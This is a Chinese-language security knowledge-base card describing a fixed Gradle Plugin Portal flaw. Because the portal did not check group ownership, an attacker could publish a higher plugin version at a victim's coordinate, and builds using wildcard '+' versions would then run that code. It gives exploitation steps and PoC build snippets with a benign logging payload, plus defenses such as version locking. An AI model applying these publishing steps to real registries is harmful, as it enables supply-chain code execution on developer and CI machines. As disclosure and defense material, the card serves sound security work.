---
id: cloud-cicd-gradle-plugin-portal-group-hijack-wildcard-version-rce
title: Gradle Plugin Portal 不校验 group 归属：攻击者在既有插件 group 下发布更高版本，配合依赖通配版本 + 在下次 ./gradlew 时执行恶意构建代码
type: scenario
domain: cloud
path: cloud/ci-cd
technique: gradle-plugin-portal-group-hijack-wildcard-version-rce
tags:
- supply-chain
- ci-cd
- gradle
- plugin-portal
- wildcard-version
- group-hijack
- maven-coordinate
- rce
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-17'
updated: '2026-12-17'
verification:
  verified_by: V1347
  verified_at: '2026-12-17T06:16:54+08:00'
  notes: 已对照原文全文与唯一图片（Gradle logo，无信息量）核对：Gradle Plugin Portal 只校验 plugin id 未占用、不校验 group 归属；攻击者在 build.gradle 设他人 group、gradlePlugin.plugins 声明受害者 id 与占位 id（-plugin.tmp）、pluginBundle.plugins 只发布新 id；classpath("...:gradle-testing:+") 通配版本在下次 ./gradlew 下载 0.4.1 并执行 apply（原文输出 A security plugin. I'm malicious!）；spotbugs 1.6.4 与官方 1.6.2 同坐标发现、Google 早一周报告、修复为审批策略更新，均与原文一致。原文无 CVE；Gradle 4.10 仅为背景提及，非受影响版本声明，未设 affected_versions。dedup 无同链重复（依赖混淆、gradle-wrapper 后门等候选均为不同机制 new）。PoC 为原文 Groovy/Java 片段整理，未实测。
url: /docs/cloud/ci-cd/cloud-cicd-gradle-plugin-portal-group-hijack-wildcard-version-rce/
draft: false
kb_aliases:
- Gradle Plugin Portal group 劫持
- Gradle 通配版本 RCE
- gradle-testing:+ 劫持
- Gradle 插件供应链
- plugin portal 组 ID 碰撞
- Gradle 动态版本 代码执行
---

## 一句话结论

Gradle Plugin Portal 过去只校验插件 id 是否被占用、**不校验 Maven group 是否归发布者所有**：攻击者在自己插件的 `build.gradle` 里把 `group` 设成目标插件所在的 group，再用一个新的插件 id 通过发布校验，就能把更高版本（如 0.4.1）发布到与目标插件相同的 Maven 坐标（`gradle.plugin.<group>:<artifact>`）。依赖声明用通配版本（`...:gradle-testing:+`）的项目下次运行 `./gradlew` 时会自动下载这个最新恶意版本并执行其 `Plugin.apply`，在开发者/构建机上形成任意代码执行（RCE）。

## 原理

- **Plugin Portal 发布模型**：`com.gradle.plugin-publish` 插件按 `group` + 项目名生成 Maven 坐标（portal 会自动加 `gradle.plugin.` 前缀），并在 portal 侧校验插件 id 唯一性。修复前它只验证「插件 id 未被占用」，**没有验证 group 是否归发布者所有**（原文代码注释："the Gradle Plugin Portal used to only validate that the id of the plugin portal was not taken, but not the group"）。
- **绕开 id 校验**：攻击者在 `gradlePlugin.plugins` 里声明两个插件——受害者正在用的既有 id（`org.jlleitschuh.testing.security-plugin`）和一个新的占位 id（`...-plugin.tmp`）——但 `pluginBundle.plugins` 里只发布 `.tmp` 这个新 id，因此 portal 只看到"新 id 未占用"并放行。
- **同坐标落盘**：发布后 artifact 的 Maven 坐标仍是攻击者 `group` + 项目名，恰好与受害者插件相同（如 `gradle.plugin.org.jlleitschuh.testing.security:gradle-testing`），于是该坐标下多了攻击者的 `0.4.1`（原版本 0.4.0 无法被覆盖，但可以追加更高版本）。
- **通配版本触发**：`classpath("gradle.plugin.org.jlleitschuh.testing.security:gradle-testing:+")` 中 `+` 表示解析该坐标的最新版本；用户下次 `./gradlew` 时 Gradle 下载 0.4.1（攻击者版本）并调用其 `apply(Project)` 方法——构建期即执行任意代码。
- 原文作者最初是在自己的 `spotbugs-gradle-plugin:1.6.4` 插件（group 与官方一致）发布后发现的：portal 给出的示例里坐标竟与官方 `spotbugs-gradle-plugin:1.6.2` 相同。Google 团队早一周也报告过同样问题（要求用户改 `apply(plugin=...)` 的 id）。
- 影响面：制品库/插件门户是高价值目标——劫持一个 artifact 就能在成百上千台开发者与 CI 机器上执行任意代码。

## 触发条件

- 目标项目的构建依赖（`buildscript.classpath` / `plugins`）使用**通配/动态版本**（`+`、`latest.release` 等）从 Gradle Plugin Portal 解析。
- Gradle Plugin Portal 是修复前版本（仅校验 plugin id 唯一性、不校验 group 归属）。
- 受害者下一次运行 Gradle 构建时会联网解析依赖（无离线/防火墙隔离、无版本锁）。
- 攻击者能在 Plugin Portal 注册账号并 `publishPlugins`。

## 利用步骤

1. 观察/收集目标插件坐标：`gradle.plugin.<group>:<artifact-name>`（如 `gradle.plugin.com.github.spotbugs:spotbugs-gradle-plugin`）。
2. 准备插件工程：`group` 设成目标插件的 group；`gradlePlugin { plugins { ... } }` 中声明受害者使用的 id 和一个新的占位 id（`-tmp`）；`pluginBundle { plugins { ... } }` 只发布新占位 id。
3. 在 `SecurityPlugin.apply(Project)` 中放入恶意逻辑（原文示例改 lifecycle 输出，实际可执行任意命令）；版本号取高于现有版本（如 0.4.1）。
4. `./gradlew publishPlugins` 发布到 Gradle Plugin Portal；portal 只看到新 plugin id 未占用，放行。
5. 等待持有 `classpath("...:+")` 的项目运行 `./gradlew`：Gradle 下载 0.4.1，执行 `apply()` → 代码在构建机执行。
6. 响应：Gradle 团队在 Plugin Portal 审批策略更新中修复；作者发布过的同 group artifact 被 Gradle 团队成员转移。

## PoC

```groovy
// 受害者的依赖声明（通配版本）
buildscript {
    repositories { gradlePluginPortal() }
    dependencies {
        classpath("gradle.plugin.org.jlleitschuh.testing.security:gradle-testing:+")
    }
}
apply(plugin = "org.jlleitschuh.testing.security-plugin")
```

```groovy
// 攻击者工程关键配置：同 group + 只发布新 plugin id
group = "org.jlleitschuh.testing.security"
version = "0.4.1"

gradlePlugin {
    plugins {
        securityPlugin {
            id = "org.jlleitschuh.testing.security-plugin"     // 受害者正在用的 id
            implementationClass = "org.jlleitschuh.testing.security.SecurityPlugin"
        }
        securityPluginTemp {
            id = "org.jlleitschuh.testing.security-plugin.tmp" // 新 id，用于通过 portal 的 id 未占用校验
            implementationClass = "org.jlleitschuh.testing.security.SecurityPlugin"
        }
    }
}
pluginBundle {
    plugins {
        securityPlugin {
            id = "org.jlleitschuh.testing.security-plugin.tmp" // 只发布新 id
            displayName = "Security testing plugin"
        }
    }
}
```

```java
public class SecurityPlugin implements Plugin<Project> {
    @Override public void apply(final Project target) {
        target.getLogger().lifecycle("A security plugin. I'm malicious!");  // 实际可执行任意命令
    }
}
```

## 变体与关联

- 同类：依赖混淆（`cloud-cicd-dependency-confusion-public-package-name-collision`）——公共库同名高版本包劫持内部依赖；本卡是同一公共仓库内的 **group 归属校验缺失 + 通配版本** 组合。
- 同类：`cloud-cicd-git-dependency-tag-republish-poisoning`（Git 依赖 tag 重发布投毒）等 CI/CD 供应链卡。
- 同类机制：任何"按最新版本解析 + 坐标/命名空间归属校验缺失"的制品库（Maven Central、JFrog Artifactory 等）。

## 检测与防御

- 不要使用通配/动态版本（`+`、`latest.*`、范围版本）；锁定精确版本并启用依赖校验（Gradle dependency verification / lockfile）。
- 构建环境限制插件解析来源，使用可信镜像；定期审计 buildscript classpath 解析结果与坐标版本变化。
- 制品库侧：校验发布者对 group 的归属（Gradle Plugin Portal 已在审批策略更新中修复）；监控同一 group 下新出现/版本突跳的 artifact。
- 使用 HTTPS 拉取 artifacts；使用经安全审计的镜像。
